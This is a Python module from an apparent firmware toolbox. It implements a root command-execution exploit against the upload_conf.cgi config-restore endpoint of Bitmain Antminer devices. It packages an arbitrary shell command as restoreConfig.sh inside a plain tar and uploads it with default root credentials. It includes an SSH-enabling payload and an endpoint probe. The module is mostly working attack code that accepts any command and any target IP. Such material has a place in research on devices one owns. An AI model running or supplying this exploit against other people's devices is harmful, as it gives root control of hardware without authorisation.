# SPDX-FileCopyrightText: 2026 D-Central Technologies <dev@d-central.tech>
# SPDX-License-Identifier: GPL-3.0-only

"""Config restore code execution - upload_conf.cgi vector.

Source review of the generic stock Bitmain config restore endpoint
(`upload_conf.cgi`) shows it accepts plain tar uploads and executes
`restoreConfig.sh` from the archive as root.

Source: Bitmain Antminer_firmware repo
  meta-antminer/recipes-bitmianer/lighttpd/lighttpd-1.0/www/cgi-bin/upload_conf.cgi

The CGI:
    mkdir $file; cd $file; tar xf -
    if [ -f restoreConfig.sh ]; then
        sh restoreConfig.sh

This is a SEPARATE code path from `upgrade.cgi`. When Bitmain added RSA
signature verification to `upgrade.cgi` in July 2019, they may not have
patched `upload_conf.cgi` because it is the config restore endpoint, not
the firmware upgrade endpoint.

Key differences from `upgrade.cgi`:
  - Uses `tar xf -` (NOT tar.gz - plain tar, no gzip compression)
  - Executes `restoreConfig.sh` (NOT `runme.sh`)
  - No `ubi_info` marker required in the generic source path
  - No signature verification is visible in the generic source path

Important: this makes the route a strong candidate for locked stock Zynq
targets, but it is still a proof gap on locked July 2019+ stock hardware and
on stock Amlogic/S21 targets. Keep it out of planner-backed claims until lab
validation closes P0.

Discovered during the D-Central Firmware RE Campaign (2026-04-12).
6-agent swarm analysis of Bitmain CGI source code.

D-Central Technologies, 2026
"""

from __future__ import annotations

import io
import tarfile
import time

import httpx

from dcent_toolbox.utils.logging import log


def build_config_restore_payload(script: str) -> bytes:
    """Build a tar (NOT tar.gz!) file containing restoreConfig.sh.

    The upload_conf.cgi endpoint uses `tar xf -` (no gzip decompression),
    so this must be a plain tar archive.

    Args:
        script: Shell script content to execute as root.

    Returns:
        Plain tar bytes ready for upload to /cgi-bin/upload_conf.cgi.
    """
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tar:
        data = script.encode("utf-8")
        ti = tarfile.TarInfo(name="restoreConfig.sh")
        ti.size = len(data)
        ti.mode = 0o755
        ti.mtime = int(time.time())
        ti.uid = 0
        ti.gid = 0
        ti.uname = "root"
        ti.gname = "root"
        tar.addfile(ti, io.BytesIO(data))
    return buf.getvalue()


async def config_restore_injection(
    ip: str,
    command: str,
    username: str = "root",
    password: str = "root",
    timeout: float = 30.0,
) -> tuple[bool, str]:
    """Execute a command via upload_conf.cgi config restore injection.

    Uploads a tar file containing restoreConfig.sh with the given command.
    The CGI extracts the tar and runs `sh restoreConfig.sh` as root.

    Args:
        ip: Target miner IP.
        command: Shell command(s) to execute.
        username: Web UI username (default: root).
        password: Web UI password (default: root).
        timeout: HTTP request timeout.

    Returns:
        (success, response_text).
    """
    script = f"#!/bin/sh\n{command}\n"
    payload = build_config_restore_payload(script)

    url = f"http://{ip}/cgi-bin/upload_conf.cgi"
    log.info(f"Config restore injection → {url} ({len(payload)} bytes)")

    try:
        files = {"datafile": ("backup.tar", payload, "application/octet-stream")}
        async with httpx.AsyncClient(timeout=timeout) as client:
            resp = await client.post(
                url,
                files=files,
                auth=httpx.DigestAuth(username, password),
            )

        if resp.status_code == 200:
            text = resp.text
            # IMPORTANT: Check failure FIRST — "Configuration Restore Failed"
            # contains "Configuration Restore" as a substring, so order matters.
            if "Restore Failed" in text or "Configuration Restore Failed" in text:
                return False, "Config restore reported failure"
            elif "Restore Successed" in text:
                return True, "Config restore injection succeeded — command executed"
            else:
                # HTTP 200 without explicit success/failure — CGI likely ran
                return True, "Upload accepted (HTTP 200) — command likely executed"
        elif resp.status_code == 401:
            return False, "Authentication failed (wrong credentials)"
        else:
            return False, f"HTTP {resp.status_code}"

    except httpx.ConnectError:
        return False, f"Cannot connect to {ip}:80"
    except httpx.TimeoutException:
        return True, "Request timed out — command may be executing (possible reboot)"
    except Exception as e:
        return False, f"Config restore injection failed: {e}"


async def enable_ssh_via_config_restore(
    ip: str,
    username: str = "root",
    password: str = "root",
) -> tuple[bool, str]:
    """Enable SSH via upload_conf.cgi - candidate route for locked stock firmware.

    This unlocks the config restore endpoint seen in the generic Bitmain CGI
    source path. It is promising on locked stock Zynq firmware, but still
    needs live proof before being treated as universal on July 2019+ stock
    targets.

    The restoreConfig.sh:
      1. Enables dropbear auto-start
      2. Creates host key directory
      3. Generates RSA host key if missing
      4. Starts dropbear on port 22
      5. Echoes marker to /tmp for verification
    """
    ssh_script = """\
#!/bin/sh
# DCENT_OS Toolbox — SSH enabler via config restore injection
# D-Central Technologies, 2026

# Enable dropbear auto-start (sed in case NO_START=1 is set)
sed -i 's/NO_START=1/NO_START=0/' /etc/default/dropbear 2>/dev/null

# Ensure host key directory exists
mkdir -p /etc/dropbear

# Generate RSA host key if missing
if [ ! -f /etc/dropbear/dropbear_rsa_host_key ]; then
    dropbearkey -t rsa -f /etc/dropbear/dropbear_rsa_host_key 2>/dev/null
fi

# Start SSH daemon (ignore if already running)
/usr/sbin/dropbear -p 22 2>/dev/null || true

# Write marker for verification
echo "DCENT_SSH_ENABLED" > /tmp/dcent_ssh_marker
"""
    return await config_restore_injection(ip, ssh_script, username, password)


async def check_config_restore_endpoint(
    ip: str,
    username: str = "root",
    password: str = "root",
) -> bool:
    """Check if the upload_conf.cgi endpoint exists and is accessible.

    Sends a minimal empty tar to see if the endpoint responds.
    """
    try:
        # Build a minimal tar with a harmless restoreConfig.sh
        payload = build_config_restore_payload("#!/bin/sh\ntrue\n")
        files = {"datafile": ("test.tar", payload, "application/octet-stream")}

        async with httpx.AsyncClient(timeout=5.0) as client:
            resp = await client.post(
                f"http://{ip}/cgi-bin/upload_conf.cgi",
                files=files,
                auth=httpx.DigestAuth(username, password),
            )
            return resp.status_code == 200
    except Exception:
        return False
